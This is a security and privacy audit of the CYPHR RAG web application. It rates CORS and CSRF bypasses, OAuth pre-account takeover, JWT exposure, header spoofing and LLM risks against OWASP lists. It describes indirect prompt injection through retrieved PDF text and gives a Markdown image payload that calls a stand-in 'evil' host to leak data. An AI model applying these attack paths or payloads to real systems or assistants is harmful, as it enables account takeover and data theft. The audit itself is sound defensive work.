# 04 — Security and Privacy Audit

This review evaluates CYPHR against **OWASP Top 10**, **OWASP API Security Top 10 (2023)**, **OWASP Top 10 for LLM Applications (2025)**, and multi-tenant isolation principles. All finding IDs map directly to [03-MASTER-FINDINGS.md](file:///home/vittal/Projects/CYPHR-RAG/CYPHR-RAG/docs/audit/03-MASTER-FINDINGS.md) and [findings.json](file:///home/vittal/Projects/CYPHR-RAG/CYPHR-RAG/docs/audit/findings.json).

---

## 1. Threat Model & Trust Boundaries

| Boundary | Untrusted Inputs | Enforcement Mechanism | Audit Assessment |
|---|---|---|---|
| **Browser -> FastAPI Edge** | `Origin`, `Referer`, `X-Forwarded-*`, cookies, Bearer JWTs, `X-CSRF-Token` | `CORSMiddleware`, `CSRFMiddleware`, `SecurityHeadersMiddleware`, `slowapi` | **BROKEN (`SEC-001`, `SEC-004`, `SEC-006`)** |
| **Authentication & OAuth** | Registration email/password, OAuth callbacks (`code`, `state`, `return_to`), Google/GitHub user claims | `auth.py`, `main.py` OAuth handlers | **BROKEN (`SEC-002`, `SEC-003`, `SEC-005`)** |
| **Tenant & Document Store** | `user_email`, `chat_id`, `filename`, uploaded PDF bytes | `get_current_user`, MongoDB queries & `$vectorSearch` filter | **PARTIAL (`SEC-007`, `ING-001`, `DATA-002`)** |
| **RAG Context -> LLM -> Browser** | PDF extracted text, chunk metadata, user query, LLM Markdown output | XML `<context>` instructions, `react-markdown`, Vercel CSP | **WEAK (`SEC-008`, `SEC-009`, `PRIV-001`)** |

---

## 2. Critical & High Application Security Findings

### 2.1 `VERCEL_ORIGIN_REGEX` Cross-Project Trust & CSRF Weaknesses (`SEC-001` — CRITICAL)
- **Global Vercel Namespace Exposure:** `backend/main.py:160-162` builds `^https://(cyphr-rag|cyphr-rag-[a-zA-Z0-9_\-]+)\.vercel\.app$`. Because any Vercel user globally can register a project named `cyphr-rag-evil` (`https://cyphr-rag-evil.vercel.app`), `is_origin_allowed()` returns `True` (confirmed dynamically). This grants any attacker-controlled `cyphr-rag-*` Vercel app:
  1. Credentialed CORS (`Access-Control-Allow-Credentials: true`), allowing cross-origin reads of `/api/csrf`, `/api/chats`, `/api/documents`, and `/api/me` if the user has a `SameSite=None` session cookie.
  2. Bypass of CSRF `Origin` checks.
  3. Bypass of OAuth `resolve_frontend_return_url()` open-redirect filtering—sending `/#token=<victim_jwt>` straight to an attacker's Vercel site!
- **CSRF Mode B Unbound Token & Missing Origin:** `CSRFMiddleware` (`main.py:420-426`) falls back to `verify_csrf_token(csrf_header)` when no `csrf_token` cookie is sent. Because `create_csrf_token()` is unbound to any user/session and `GET /api/csrf` is unauthenticated, any valid token passes Mode B for any victim's `access_token` cookie—and requests omitting `Origin` pass (`main.py:392`, confirmed `200 OK` dynamically).
- **CSRF Mode A Unverified String Comparison:** When `csrf_cookie` is present (`main.py:408-418`), `CSRFMiddleware` checks `hmac.compare_digest(csrf_cookie, csrf_header)` without verifying the HMAC signature (`200 OK` with `"arbitrary-attacker-string"`).

### 2.2 OAuth Pre-Account Takeover & Unverified Linking (`SEC-002` — CRITICAL)
- `POST /api/register` (`main.py:533-571`) creates password accounts without email verification or unique email indexing.
- `google_callback` (`main.py:732-740`) and `github_callback` (`main.py:903-911`) query `users_collection.find_one({"email": email})`. If an attacker pre-registers `[redacted test address]` before the victim signs up, the victim later signs in via Google/GitHub into that same database document while the attacker's `hashed_password` remains active—granting persistent silent read/write access to the victim's uploaded documents and chat threads.
- **Additional OAuth flaws:**
  - `github_callback` (`main.py:877`) accepts `user_data.get("email")` from `/user` without checking `verified=True` via `/user/emails`.
  - `github_callback` (`main.py:820`) requires `code: str`, returning HTTP 422 JSON if a user cancels GitHub consent (`?error=access_denied`, confirmed dynamically).
  - Email local-part case sensitivity (`[redacted test address]` vs `[redacted test address]`) splits tenant namespaces.

### 2.3 Client-Side JWT Exposure & Missing Token Revocation (`SEC-003` — HIGH)
- JWTs are returned in `/api/login` & `/api/register` JSON (`main.py:569, 604`) and OAuth redirect fragments (`/#token=...` at `main.py:746, 917`), stored in `localStorage` (`frontend/src/utils/token.js`), and sent as `Authorization: Bearer` headers (`frontend/src/main.jsx:62`).
- Storing a 24-hour JWT in `localStorage` defeats HttpOnly cookie XSS isolation, compounded by `script-src 'unsafe-inline'` in `frontend/vercel.json:8` and absent CSP in `frontend/Caddyfile` (`SEC-008`).
- `POST /api/logout` (`main.py:941-953`) only clears the cookie; replaying the JWT via Bearer or cookie still returns `200 OK` (`ADV-03`).

### 2.4 Proxy Trust & Rate-Limit Spoofing (`SEC-004` — HIGH)
- `backend/Dockerfile:16` hardcodes `--forwarded-allow-ips *`, contradicting `backend/.env.example:37` and allowing `X-Forwarded-For` IP spoofing to bypass IP rate limits and `X-Forwarded-Host` injection into `get_canonical_backend_url()` when `BACKEND_URL` is unset (`ADV-04`).
- `dynamic_key_func` (`main.py:42-56`) skips checking `Authorization: Bearer` if an invalid `access_token` cookie exists, while `get_current_user` (`main.py:519-521`) falls back to `Bearer`, enabling trivial rate-limit downgrade from user-keyed to IP-keyed.

### 2.5 Unhandled 500s, Weak Passwords, and Unbounded Inputs (`SEC-005`, `SEC-006` — MEDIUM)
- `RegisterRequest` allows empty password `""`; `TitleRequest` accepts `""` and unbounded strings; `ChatRequest.message` has no max length (`SEC-005`).
- Unhandled exceptions (`GET /api/documents` DB failure, `ValueError: Invalid salt` on malformed `hashed_password`, GitHub error dict) route to Starlette `ServerErrorMiddleware` outside `CORSMiddleware`, returning 500 with `Access-Control-Allow-Origin: null` (`SEC-006`).

---

## 3. OWASP Top 10 for LLM Applications (2025) Assessment

| OWASP LLM Risk | Status in CYPHR | Evidence & Findings |
|---|---|---|
| **LLM01: Prompt Injection** | **VULNERABLE** | `services.py:366-411` embeds raw retrieved chunks inside `<context>{context}</context>` and raw `query` + `all_filenames` inside the **`system`** role message with no delimiter escaping (`SEC-009`). |
| **LLM02: Sensitive Info Disclosure** | **PARTIAL RISK** | Multi-tenant `$vectorSearch` filters by `user_email`, but `SEC-002` account takeover, `SEC-007` flat KB + mutable email FK, and `OBS-001` logging raw user queries at `INFO` risk disclosure. |
| **LLM03: Supply Chain** | **AT RISK** | Unpinned `requirements.txt`, `pypdf 6.16.2`, `PyJWT 2.13.0`, 13 `npm audit` vulns (`follow-redirects` high in prod), and unvetted third-party LLM proxy domains (`OPS-001`, `PRIV-001`). |
| **LLM04: Data/Model Poisoning** | **AT RISK** | Unsanitized PDFs ingested with no content inspection or single-KB scoping (`SEC-007`, `ING-001`). |
| **LLM05: Improper Output Handling** | **PARTIAL RISK** | `react-markdown` `defaultUrlTransform` blocks `javascript:` URLs (`safeProtocol`), **but** Caddy lacks CSP `img-src`, allowing indirect prompt injection to render external Markdown tracking images (`![x](https://evil/leak?...)`) (`SEC-008`). |
| **LLM06: Excessive Agency** | **MITIGATED** | No LLM tool/function calling or code execution is implemented; LLM only returns text. |
| **LLM07: System Prompt Leakage** | **LOW/PARTIAL RISK** | System prompt contains no secrets, though it exposes `all_filenames` and system rules if elicited via injection (`SEC-009`). |
| **LLM08: Vector & Embedding Weaknesses** | **VULNERABLE** | No `embedding_model` filter in `$vectorSearch` (`EMB-001`), duplicate uploads pollute retrieval (`ING-001`), `vectorSearchScore` ignored (`RET-001`), no per-KB boundary (`SEC-007`). |
| **LLM09: Misinformation** | **VULNERABLE** | Forced `i==0` citation on abstentions (`CITE-001`), ignored similarity scores (`RET-001`), no claim verification or eval harness (`EVAL-001`). |
| **LLM10: Unbounded Consumption** | **PARTIAL RISK** | `slowapi` (`20/min` chat, `10/hr` upload) + `MAX_PDF_SIZE_MB=25` exist, but `ChatRequest.message` has no max length (`SEC-005`), `AsyncOpenAI` has 600s timeout (`REL-001`), and `Dockerfile` allows IP spoofing (`SEC-004`). |

---

## 4. Tenant & Knowledge Base Isolation Matrix (`SEC-03`)

| Resource / Operation | Isolation Key | Enforced Server-Side? | Residual Isolation Gaps |
|---|---|---|---|
| Vector Search (`/chat`) | `user_email` from JWT | Yes (`$vectorSearch` pre-filter) | Missing `kb_id`, missing `embedding_model`, mutable `user_email` FK (`SEC-007`, `EMB-001`); takeover via `SEC-002` |
| Document List / Delete | `user_email` from JWT | Yes | Slash filenames undeletable (`ING-001`); no `doc_id` or `kb_id` |
| Chat List / Read / Rename / Delete | `user_email` + `chat_id` | Yes | Missing unique `chat_id` index (`DATA-002`); concurrent write race (`DATA-001`) |
| Knowledge Base Scope (Same User) | **None** | **No** | Single flat pool per user (`SEC-007`) |

---

## 5. Privacy & External Data Flow Governance (`PRIV-01`)

Every uploaded PDF's extracted text leaves the CYPHR application boundary to:
1. **MongoDB Atlas** (persistent storage of extracted chunk text, embeddings, filenames, chat transcripts, and user emails—without user-controlled encryption or self-service export/deletion of account/chat history in bulk).
2. **Jina AI (`api.jina.ai`)** (receives every document chunk and query/condensed query).
3. **LLM Providers** (`llm_providers.py`): Alongside official **Google Gemini** and **Groq** APIs, CYPHR registers four third-party proxy endpoints (`tokenforge.ai.studio`, `conduit.ozdoev.net`, `api.justwoker.icu`, `tabitoken.com`). Their data retention, logging, regional residency, and training policies are unverified, contradicting `frontend/public/privacy.html:178` ("These inputs are not used to train third-party foundation models").
4. **Disclosure Accuracy:** `privacy.html:149-150` inaccurately states "Argon2/bcrypt" and "user ID" when SHA-256+bcrypt and `user_email` are used, and `services.py:284` logs raw user queries at `INFO` level (`OBS-001`).
